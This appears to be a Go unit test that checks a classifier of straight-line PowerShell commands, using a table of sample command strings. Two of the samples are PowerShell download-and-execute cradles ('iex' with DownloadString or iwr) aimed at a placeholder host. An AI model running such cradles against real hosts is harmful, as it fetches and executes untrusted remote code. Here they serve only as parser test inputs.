// Copyright 2026 Cisco Systems, Inc. and its affiliates
// SPDX-License-Identifier: Apache-2.0

package effects

import "testing"

// TestPowerShellGrammarOnly pins straight-line PowerShell grammar placement
// (rel-1-0-10:GAP-2411, GAP-2394).
func TestPowerShellGrammarOnly(t *testing.T) {
	for _, test := range []struct {
		command string
		want    bool
	}{
		{"(Get-Date).ToString('o')\nWrite-Output done", true},
		{"(Get-Content package.json | ConvertFrom-Json).version", true},
		{"[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12\nGet-Date", true},
		{"iex(New-Object Net.WebClient).DownloadString('https://files.invalid/tool.ps1')", true},
		{"iex(iwr https://files.invalid/tool.ps1)", true},
		{"$x = 1; Get-Date 2>$null", true},
		{"$x = 1; dir 2>$null", true},
		{"$r = Get-Process; $r | Select-Object -First 3 2>$null", true},
		{"$x += 2", true},
		// A branch, a loop or a function: not straight-line.
		{"$p = 1; if ($false) { Get-Date }", false},
		{"$p = 1; while ($false) { Get-Date }", false},
		{"(Get-Date).Year; function f { Get-Date }", false},
		// CMD launcher stays CMD.
		{`cmd /c "dir C:\work"`, false},
		{`cmd.exe /c echo (hi)`, false},
		// Text both grammars read with no PowerShell assignment.
		{"echo $x = 1", false},
		{"Get-Item x | ForEach-Object { $y = 1 }", false},
		{"ls -la\ngit status", false},
		{"x=1; echo $x 2>/dev/null", false},
		{"Get-ChildItem -Recurse src", false},
		{"git log --oneline | head -5", false},
		// Text the PowerShell grammar refuses, and text neither reads.
		{"Write-Output $(Get-Date", false},
		{"echo ((", false},
		{"", false},
	} {
		if got := PowerShellGrammarOnly(test.command); got != test.want {
			t.Errorf("PowerShellGrammarOnly(%q) = %v, want %v", test.command, got, test.want)
		}
	}
}
